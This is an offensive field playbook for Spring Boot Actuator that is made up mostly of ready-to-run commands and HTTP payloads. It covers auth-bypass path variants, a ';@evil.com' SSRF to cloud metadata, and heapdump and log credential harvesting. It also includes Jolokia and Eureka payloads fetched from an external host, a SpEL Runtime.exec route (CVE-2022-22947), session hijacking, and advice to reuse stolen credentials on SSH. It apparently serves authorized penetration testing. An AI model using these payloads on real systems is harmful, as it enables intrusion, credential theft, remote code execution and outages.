# Spring Boot Actuator — Field Playbook

## Actuator discovery and base-path mapping

**When to use:** Any time you have a Spring Boot HTTP target and need to know whether Actuator is exposed and under which prefix.

**Preconditions:** HTTP access to the target. Default Actuator exposure is limited (`/health`, `/info`); everything else needs `management.endpoints.web.exposure.include` to opt in, or `management.endpoints.enabled-by-default=false` to opt out. Spring Boot 1.x registers endpoints at the root path; 2.x+ uses `/actuator/`.

1. Probe both prefixes and both the app port and the management port (often 8080 vs 8081). The management port may differ from the application port; the Actuator base path may differ from the application context path.

```
curl -s -o /dev/null -w '%{http_code} ' http://target:8080/health http://target:8080/actuator/health
curl -s -o /dev/null -w '%{http_code} ' http://target:8081/health http://target:8081/actuator/health
```

2. Enumerate endpoint names with a Spring wordlist (SecLists `spring-boot.txt`) or a template-based scanner:

```
curl -s http://target:8080/actuator | jq -r '.links[].href' 2>/dev/null
ffuf -u http://target:8080/actuator/FUZZ -w http://target:8080/FUZZ -wl /path/to/spring-boot.txt
nuclei -u http://target:8080 -tags spring
```

3. Record which of the following answer `200` or redirect rather than `404`/`401`. Any hit is a lead.

| Endpoint | Spring versions / exposure | What it yields |
|---|---|---|
| `/env`, `/actuator/env` | 1.x–2.x, opt-in | Property map, creds; writable → see Env modification |
| `/heapdump` | opt-in | Full JVM heap with secrets |
| `/logfile` | opt-in | Raw application log file |
| `/loggers` | opt-in | Log-level read/write → see Loggers abuse |
| `/mappings` | opt-in | Every controller route and handler method |
| `/beans` | opt-in | Object graph, class names, versions |
| `/configprops` | opt-in | Bound configuration properties |
| `/trace`, `/httpexchanges` | opt-in | Recent requests, headers, bodies |
| `/shutdown`, `/restart` | opt-in | Service stop/restart (destructive) |
| `/dump` | 1.x-era | Thread dump / heap info |
| `/sessions` | Spring Session + opt-in | Session IDs for a known username |
| `/sbom` | SBOM generated/configured | Dependency inventory |
| `/gateway/**` | Spring Cloud Gateway | Route table + route write ops |
| `/jolokia` | Jolokia on classpath | JMX access → see Jolokia |

4. Treat a `401`/`403` on the Actuator root while `/actuator/health` is `200` as "Actuator present, management security on" — do not stop; check whether the management port is exposed unauthenticated, and check for a separate `management.server.port`.

## Spring auth bypass probing

**When to use:** Protected endpoints return `401`/`403`, but the target is suspected of a misconfigured Spring Security filter chain (permissive `antMatchers`, missing `.anyRequest().authenticated()`, or a filter that normalizes paths inconsistently).

**Preconditions:** A set of candidate protected URLs (e.g. `/admin`, `/api/**`, `/actuator/env`) and knowledge of the app's stack (Spring MVC vs WebFlux, Spring Security present or absent).

1. Test whether authentication is enforced at all on actuator-relevant paths. A `404` on `/actuator/env` while `/actuator/health` returns a body means the endpoint is simply not exposed; a `401` means exposure is filtered.

2. Probe path-normalization variants against one protected URL. Compare status codes and body length; a bypass is a variant returning `200` with real content.

```
curl -s -o /dev/null -w '%{http_code} %{size_download}\n' 'http://target:8080/admin'
curl -s -o /dev/null -w '%{http_code} %{size_download}\n' 'http://target:8080/admin/'
curl -s -o /dev/null -w '%{http_code} %{size_download}\n' 'http://target:8080/admin..;/'
curl -s -o /dev/null -w '%{http_code} %{size_download}\n' 'http://target:8080/admin/..;/'
curl -s -o /dev/null -w '%{http_code} %{size_download}\n' 'http://target:8080/%2e%2e;/admin'
curl -s -o /dev/null -w '%{http_code} %{size_download}\n' 'http://target:8080/;/admin'
curl -s -o /dev/null -w '%{http_code} %{size_download}\n' 'http://target:8080/actuator;/env'
```

3. Repeat against the Actuator prefix itself and against double-encoded and case-varied forms (`/Actuator/env`, `/actuator/%65nv`). Matrix-parameter and `;`-based variants also matter for the SSRF technique below.

4. Confirm any bypass by fetching a body and checking it is the real endpoint payload, not a generic error page.

## Matrix-parameter SSRF (Spring path parsing)

**When to use:** The app is Spring-based, you control the request path, and you want to make the server issue an outbound request to an address you choose (internal metadata service, internal admin host, callback).

**Preconditions:** Spring's handling of `;` matrix parameters in the path, plus a request path or proxy that passes `;` through unmodified. Behavior differs between Spring versions and between servlet and reactive stacks — validate with a callback before relying on it.

1. Send a path whose first segment is `;@<host>`, keeping the original `Host` header so routing still matches the target app.

```
GET ;@evil.com/url HTTP/1.1
Host: target.com
Connection: close
```

2. Replace `evil.com` with a controlled callback host and confirm the outbound hit. If the callback arrives but the URL path is wrong, vary the tail (`/url`, `/`, `/actuator/env`) and try `;@host` on a deeper path.

3. Pivot the same technique to reach loopback or link-local targets, e.g. `;@127.0.0.1:8080/` or `;@169.254.169.254/latest/meta-data/`, then read the response — some paths echo the proxied body.

4. Pair with an exposed Actuator to widen the reachable set: `/actuator/env` may list internal service URLs that the SSRF can then reach.

## HeapDump secrets mining

**When to use:** `/actuator/heapdump` (or `/heapdump` on 1.x) returns a snapshot. Expect DB credentials, API keys, Basic-Auth headers, internal service URLs, and Spring property maps.

**Preconditions:** `heapdump` endpoint enabled and web-exposed (opt-in in all supported versions); enough disk space on your side for a full heap (often hundreds of MB).

1. Download and triage with `strings`:

```
wget http://target/actuator/heapdump -O heapdump
strings -a heapdump | grep -nE 'Authorization: Basic|jdbc:|password=|spring\.datasource|eureka\.client'
```

2. Decode any Basic credentials found:

```
printf %s 'RXhhbXBsZUJhc2U2NEhlcmU=' | base64 -d
```

3. Extract deeper with an automated tool:

```
java -jar JDumpSpider-*.jar heapdump
```

4. For interactive work, load the file into VisualVM and run the OQL query:

```
select s.toString()
from java.lang.String s
where /Authorization: Basic|jdbc:|password=|spring\.datasource|eureka\.client|OriginTrackedMapPropertySource/i.test(s.toString())
```

5. Interpret the hits:

| Object / pattern | Meaning |
|---|---|
| `DataSourceProperties`, `HikariDataSource` | `url`, `username`, `password` for backing DB |
| `OriginTrackedMapPropertySource` | `management.endpoints.web.exposure.include`, service ports, embedded Basic-Auth in URLs (e.g. Eureka `defaultZone`) |
| `Authorization: Basic ...` in strings | Captured live request headers |
| `spring.datasource.*` / `eureka.client.*` | Raw property values with secrets |

6. Validate every credential against the actual service before reporting it. A heap credential for Eureka proves only what the heap contains — it does not prove the credential grants the registry write operation you want, nor that clients route traffic to a modified instance.

7. Reuse recovered credentials broadly (adjacent services, management ports, SSH accounts) — they frequently work outside the app that leaked them.

## Jolokia exposure and `reloadByURL`

**When to use:** `/jolokia` is reachable. Jolokia exposes JMX over HTTP; the Logback JMX `reloadByURL` action fetches a logging config from an external URL, which can lead to blind XXE or RCE through crafted XML.

**Preconditions:** Jolokia on the classpath (Jolokia core or the Spring Boot Jolokia endpoint) and the endpoint exposed. The victim Logback version must accept a URL-based config reload via JMX; results are blind unless a callback is observable.

1. Confirm the endpoint and version:

```
curl -s http://target:8090/jolokia | head -c 400
curl -s http://target:8090/actuator/jolokia | head -c 400
```

2. Trigger `reloadByURL` against a Logback XML you control. The JMX URL encodes `/` as `!/` and `:` as `:`.

```
http://localhost:8090/jolokia/exec/ch.qos.logback.classic:Name=default,Type=ch.qos.logback.classic.jmx.JMXConfigurator/reloadByURL/http:!/!/artsploit.com!/logback.xml
```

3. Host the XML with an external entity pointing at a local file or a listener you control, then confirm via the callback that the fetch and parse occurred. Use a benign file first to validate the mechanism, escalate to a write primitive only with approval.

4. If Jolokia is present but `reloadByURL` is unavailable, enumerate MBeans for other write-capable operations:

```
curl -s http://target:8090/jolokia/list | jq '.value | keys[]'
```

## Env endpoint: property read and modification

**When to use:** `/env` (1.x root, 2.x `/actuator/env`) is reachable and writable. Writable env + Spring Cloud libraries = runtime property control, often RCE. Readable env alone still leaks credentials and internal URLs.

**Preconditions:** `env` endpoint enabled and web-exposed; for write operations the app must reload properties from the environment (Spring Cloud `bootstrap`/`config`/`eureka` components present). Spring Boot 2.x uses JSON for property writes; 1.x-era examples commonly use form encoding.

1. Read the property map first. Dump and mine:

```
curl -s http://target:8090/actuator/env | jq .
curl -s http://target:8090/actuator/env | jq -r '.propertySources[].properties | to_entries[] | "\(.key)=\(.value)"' | grep -iE 'password|secret|token|key|jdbc|uri|url'
```

2. Confirm write capability with a harmless, reversible property, and check the response for the updated value:

```
curl -s -X POST http://target:8090/actuator/env -H 'Content-Type: application/json' -d '{"name":"probe.value","value":"probe"}'
curl -s http://target:8090/actuator/env | jq '.propertySources[].properties["probe.value"]'
```

3. Spring Boot 2.x write of a `eureka.client.serviceUrl.defaultZone` value that triggers XStream deserialization in the Eureka client (form-encoded example, 1.x-era target):

```
POST /env HTTP/1.1
Host: 127.0.0.1:8090
Content-Type: application/x-www-form-urlencoded
Content-Length: 65

eureka.client.serviceUrl.defaultZone=http://artsploit.com/n/xstream
```

4. Spring Boot 2.x equivalent (JSON body):

```
curl -s -X POST http://target:8090/actuator/env -H 'Content-Type: application/json' \
 -d '{"name":"eureka.client.serviceUrl.defaultZone","value":"http://artsploit.com/n/xstream"}'
```

5. Other high-value writable settings, by intent:

| Property | Abuse |
|---|---|
| `spring.datasource.tomcat.url` | Repoint DB connection to attacker-controlled server |
| `spring.datasource.tomcat.validationQuery` | SQL injection into validation query |
| `spring.datasource.tomcat.max-active` | Pool exhaustion / resource pressure |
| `spring.cloud.function.routing-expression` | SpEL routing change (see SpEL routing) |
| `logging.level.*` / `logging.file.*` | Log capture or log path control |

6. Validate the effect after each write (service re-registration, changed routing, new connection target) and restore the original value afterwards. A changed env is a live configuration change on the target.

## Loggers and logfile abuse

**When to use:** `/actuator/loggers` is writable and the application log is readable (via `/actuator/logfile`, `logging.file.path` from `/env`, or a known path). Verbose logging of security/web packages captures credentials passed during login.

**Preconditions:** `loggers` endpoint exposed and writable; log file readable at a location you can reach.

1. List available loggers and their current levels:

```
curl -s http://target/actuator/loggers | jq .
```

2. Raise verbosity on the packages that handle authentication and request processing:

```
curl -s -X POST http://target/actuator/loggers/org.springframework.security \
-H 'Content-Type: application/json' -d '{"configuredLevel":"TRACE"}'
curl -s -X POST http://target/actuator/loggers/org.springframework.web \
-H 'Content-Type: application/json' -d '{"configuredLevel":"TRACE"}'
curl -s -X POST http://target/actuator/loggers/org.springframework.cloud.gateway \
-H 'Content-Type: application/json' -d '{"configuredLevel":"TRACE"}'
```

3. Locate the log sink if `/actuator/logfile` is not exposed:

```
curl -s http://target/actuator/env | jq '.propertySources[].properties | to_entries[] | select(.key|test("^logging\\.(file|path)"))'
```

4. Harvest credentials from the log:

```
curl -s http://target/actuator/logfile | strings | grep -nE 'Authorization:|username=|password='
```

5. Trigger authentication traffic (login attempt with a known account, or a form POST carrying Basic-Auth) after step 2, then re-read the log. In gateway-fronted setups, gateway/security TRACE output often shows headers and form bodies verbatim.

6. If `/actuator/httpexchanges` is exposed, it may already contain recent request metadata including sensitive headers:

```
curl -s http://target/actuator/httpexchanges | jq '.exchanges[]? | {request:{headers:.request.headers,uri:.request.uri}}'
```

7. Reset levels when done:

```
curl -s -X POST http://target/actuator/loggers/org.springframework.security \
-H 'Content-Type: application/json' -d '{"configuredLevel":null}'
curl -s -X POST http://target/actuator/loggers/org.springframework.web \
-H 'Content-Type: application/json' -d '{"configuredLevel":null}'
curl -s -X POST http://target/actuator/loggers/org.springframework.cloud.gateway \
-H 'Content-Type: application/json' -d '{"configuredLevel":null}'
```

## Spring Cloud Gateway actuator: route table control

**When to use:** The app is Spring Cloud Gateway and the gateway actuator is reachable. The read side enumerates internal backends; the write side (create/delete/refresh) lets you proxy traffic to arbitrary internal URIs.

**Preconditions:** Current versions disable gateway actuator access by default. `management.endpoint.gateway.access=read-only` (the default posture in many deployments) permits listing but blocks create/delete/refresh. Read-only access still discloses internal hostnames and filter classes, which is valuable on its own.

1. Read the route table and filters:

| Request | Use |
|---|---|
| `GET /actuator/gateway/routes` | Every route with `route_id`, predicates, filters, backend `uri` (internal hostnames) |
| `GET /actuator/gateway/globalfilters` | Filter classes |
| `GET /actuator/gateway/routefilters` | Route filter classes |
| `POST /actuator/gateway/routes/` | Create a route (201 on success) |
| `POST /actuator/gateway/refresh` | Apply route changes |
| `DELETE /actuator/gateway/routes/` | Remove a route created via the actuator |

```
curl -s http://target/actuator/gateway/routes | jq '.[] | {route_id,uri,predicates,filters}'
curl -s http://target/actuator/gateway/globalfilters | jq .
curl -s http://target/actuator/gateway/routefilters | jq .
```

2. Confirm write access before attempting creation: a `POST /actuator/gateway/routes/` that returns `405`/`403` means read-only. Only proceed to route creation with explicit approval — the route is live for every client.

3. If write access exists, create a route with a unique path predicate pointing at a backend of interest, then refresh. Current versions expect shortcut strings such as `"Path=/mypath/**"` in the body.

4. Delete the route and refresh again afterwards, so no attacker-controlled route remains active.

## Gateway route filter arguments evaluated as SpEL

**When to use:** You can create gateway routes (above). Filter arguments written as `#{...}` are evaluated as SpEL when routes refresh.

**Preconditions / versions:** In Spring Cloud Gateway 3.1.0 and 3.0.6 or earlier, evaluation used `StandardEvaluationContext`, so arbitrary expressions ran, including `T(java.lang.Runtime)` (CVE-2022-22947). The fix moved to `SimpleEvaluationContext`, which still permits argument-less bean method calls. `spring.cloud.gateway.restrictive-property-accessor.enabled` (default `true`) blocks those bean calls; if it is set to `false`, bean getters and argument-less methods remain reachable from route filters.

1. Confirm the gateway version first (`/actuator/gateway/routes` output, `/actuator/env` `spring.cloud.gateway.*` properties, or the SBOM). Older than the fix = `StandardEvaluationContext` path.

2. Any filter implementing `ShortcutConfigurable` is a candidate, not just `RewritePath`. Inspect `GET /actuator/gateway/routefilters` and `GET /actuator/gateway/globalfilters` for the classes present.

3. Create a route whose filter argument carries an expression, then refresh. Historical structured body format used by affected versions (current Gateway documentation requires shortcut strings for predicates and filters, so this body is not a current-version request format):

```
POST /actuator/gateway/routes/new_route HTTP/1.1
Host: target
Content-Type: application/json

{
"predicates": [{"name": "Path", "args": {"_genkey_0": "/new_route/**"}}],
"filters": [{
"name": "RewritePath",
"args": {
"_genkey_0": "#{T(java.lang.Runtime).getRuntime().exec(\"touch /tmp/x\")}",
"_genkey_1": "/${path}"
}
}],
"uri": "https://example.com",
"order": 0
}

POST /actuator/gateway/refresh HTTP/1.1
Host: target
Content-Type: application/json
```

4. On `SimpleEvaluationContext`-only targets, test the reduced surface: information disclosure via a bean getter such as `#{@gatewayProperties.toString}`, and impact via a no-arg bean method such as `#{@reactorServerResourceFactory.destroy}`. The first leaks gateway configuration; the second stops the server.

5. Clean up: delete the route, refresh, and confirm the route list is back to baseline. Confirm the service is still running if you used the destroy method — restore it only with approval.

## Spring Cloud Function routing-expression SpEL

**When to use:** The application uses Spring Cloud Function and you can modify properties (writable `/env`) or send headers. The function to execute is selected by `spring.cloud.function.routing-expression`.

**Preconditions:** Spring Cloud Function present. Expressions arriving in HTTP/message headers are evaluated with `SimpleEvaluationContext` in current versions; expressions set as application properties or environment variables are evaluated with `StandardEvaluationContext`, giving full Java access. So the property path is the dangerous one, and it requires write access to the environment.

1. Detect the dependency and current routing setting:

```
curl -s http://target/actuator/env | jq '.propertySources[].properties | to_entries[] | select(.key|test("spring.cloud.function"))'
```

2. With writable env, set the routing expression to a benign marker and confirm routing actually changes (which function receives the message):

```
curl -s -X POST http://target/actuator/env -H 'Content-Type: application/json' \
 -d '{"name":"spring.cloud.function.routing-expression","value":"probeFunction"}'
```

3. Only if the property path evaluates with full Java access (verify version behavior first) attempt a code-execution expression; otherwise use the property to redirect routing to an unintended function. The header-based variant has a separate, narrower exploitation path.

4. Restore the original routing expression and re-verify routing.

## Exposed Spring Session IDs

**When to use:** The app uses Spring Session and the `sessions` actuator is exposed. You can then act as any user whose session ID you obtain.

**Preconditions:** Spring Session present and the `sessions` endpoint exposed. A 404 means either Spring Session is absent or the endpoint is not exposed — it does not confirm either condition alone. The Actuator base path and management port may differ from the application path and port.

1. Query sessions for a known username and list IDs with expiry:

```
curl -s 'http://target:8080/actuator/sessions?username=alice' | jq '.sessions[] | {id,expired,lastAccessedTime}'
```

2. Fetch a single session's details:

```
curl -s 'http://target:8080/actuator/sessions/<id>' | jq .
```

3. Test whether the ID is accepted as the application's session cookie in a separate client, keeping the same host/port as the app and using the cookie name the app expects (`SESSION`, `JSESSIONID`, or a custom name from the session config):

```
curl -s -b 'SESSION=<id>' http://target:8080/ -o /dev/null -w '%{http_code}\n'
```

4. Check `expired` and `lastAccessedTime` — skip expired IDs and prefer the most recently accessed session.

5. Do not call `DELETE /actuator/sessions/<id>` during discovery: it invalidates the session and logs the user out. Use it only when the task explicitly requires session invalidation.

## Exposed software bill of materials

**When to use:** The target exposes `/actuator/sbom`. An SBOM gives exact dependency names and versions, turning a blind version guess into a targeted check.

**Preconditions:** An SBOM must have been generated or configured (`sbom.enabled=true`, or a build-time SBOM wired into the endpoint) and be web-exposed. An accessible Actuator root alone does not imply an SBOM exists. The component-filtering example assumes CycloneDX JSON; SPDX responses have a different shape.

1. List SBOM IDs:

```
curl -s http://target:8080/actuator/sbom | jq .ids
```

2. Fetch each ID (usually `application`) and extract components:

```
curl -s http://target:8080/actuator/sbom/application | jq '.components[]? | {name,version}'
```

3. Run a template that checks both root-level and `/actuator/` paths:

```
nuclei -u http://target:8080 -id springboot-sbom
```

4. Feed the extracted name/version pairs into a vulnerability matcher (local CVE data, OSV API, or a scanner) and prioritize components that are internet-facing, deprecated, or known to be reachable from the app's usage.

5. Use SBOM versions to validate the Actuator behavior you observe (e.g. confirm Spring Cloud Gateway 3.1.0/3.0.6-or-earlier for the SpEL path above, or Spring Boot 1.x vs 2.x base-path expectations).

## Post-exploitation checklist for Actuator findings

**When to use:** After any write-capable Actuator finding, to leave the target as you found it and to close out the report.

1. Restore every property you changed (`/env` values, routing expressions).
2. Reset all loggers you raised to `null` (or the original level you recorded in step 1 of the loggers section).
3. Delete any gateway routes you created and `POST /actuator/gateway/refresh`, then diff `/actuator/gateway/routes` against your baseline capture.
4. Confirm the application still serves traffic (`/` returns expected status, health is `200`).
5. Delete any heapdump/sbom/logfile artifacts you pulled, or note their paths in the report.
6. Record, per finding: endpoint, HTTP method, auth state (unauthenticated / any-auth / admin), Spring Boot version, and whether the effect was verified end-to-end or inferred.
